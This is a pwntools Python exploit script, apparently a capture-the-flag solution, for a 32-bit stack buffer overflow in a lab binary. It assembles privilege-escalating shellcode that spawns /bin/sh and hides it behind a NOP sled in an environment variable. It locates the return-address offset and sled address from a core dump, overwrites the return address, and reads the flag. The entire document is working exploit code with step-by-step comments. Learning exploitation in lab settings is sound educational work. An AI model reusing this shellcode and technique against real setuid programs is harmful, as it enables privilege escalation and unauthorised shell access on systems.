from pwn import *
import os, re

context.arch = 'i386'
DEBUG = False
elf = ELF('./stack-ovfl-use-envp-32')

# I first defined the 32-bit shellcode that escalates privileges and
#   spawns a shell.

shellcode = asm('''
    .att_syntax
    .att_mnemonic
    
    push $50
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f6e
    push $0x69622f2f
    
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
''')

# Instead of putting the shellcode in the buffer, I placed it into an
#   environmental variable named "SHELLCODE". I added a 1000-byte NOP sled
#   (\x90) before it to act as a landing pad for the CPU.

env = {"SHELLCODE": b'\x90' * 1000 + shellcode}

# I ran the program with my custom environment and sent a cyclic pattern
#   to trigger a crash so I could find the correct offsets.

io = elf.process(env=env)
io.sendline(cyclic(512))
io.wait()
core = io.corefile

# I used the core file to search the stack for my NOP sled, giving me
#   the address of my environmental variable. I also found the exact
#   offset where the return address was overwritten.

env_address = core.stack.find(b'\x90' * 500)
fault_address = core.fault_addr
offset = cyclic_find(fault_address)
os.unlink(core.path)

if DEBUG:
    context.log_level = 'DEBUG'
    context.terminal = ['tmux', 'splitw', '-h']
    io = gdb.debug(elf.path, env=env)
else:
    io = elf.process(env=env)

# I constructed the payload by padding with 'A's up to the offset,
#   then appended the address of the environmental variable. This forces
#   the program to jump into my NOP sled on the stack.

payload = b'A' * offset
payload += p32(env_address)
io.sendlineafter(b'name: \n', payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
